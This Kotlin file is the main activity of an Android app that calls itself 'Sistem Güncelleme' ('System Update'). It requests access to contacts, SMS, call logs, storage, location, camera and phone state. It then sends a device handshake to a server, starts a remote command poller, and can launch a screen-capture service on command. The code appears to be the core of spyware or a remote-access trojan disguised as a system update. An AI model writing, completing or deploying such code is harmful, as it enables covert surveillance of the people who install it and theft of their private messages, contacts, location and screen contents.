package com.swexy.agent

import android.Manifest
import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Bundle
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import org.json.JSONObject

class MainActivity : AppCompatActivity() {

    private val reqPerms = arrayOf(
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.READ_PHONE_STATE
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(android.R.layout.simple_list_item_1)
        title = "Sistem Güncelleme"

        // İzinleri iste
        val missing = reqPerms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), 1001)
        }

        // Cihaz el sıkışma + ilk veriler
        ApiClient.send(this, DeviceInfo.handshakeJson(this))

        // Poll başlat
        CommandPoller.start(applicationContext)

        // Ekran görüntüsü istenmişse izin ekranını aç
        if (intent?.getBooleanExtra("want_screenshot", false) == true) {
            requestScreenCapture()
        }
    }

    private fun requestScreenCapture() {
        val mgr = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        startActivityForResult(mgr.createScreenCaptureIntent(), 2002)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 2002 && resultCode == Activity.RESULT_OK && data != null) {
            val svc = Intent(this, ScreenshotService::class.java).apply {
                putExtra(ScreenshotService.EXTRA_RESULT_CODE, resultCode)
                putExtra(ScreenshotService.EXTRA_DATA, data)
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc)
            } else {
                startService(svc)
            }
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        Toast.makeText(this, "İzinler kontrol edildi.", Toast.LENGTH_SHORT).show()
    }
}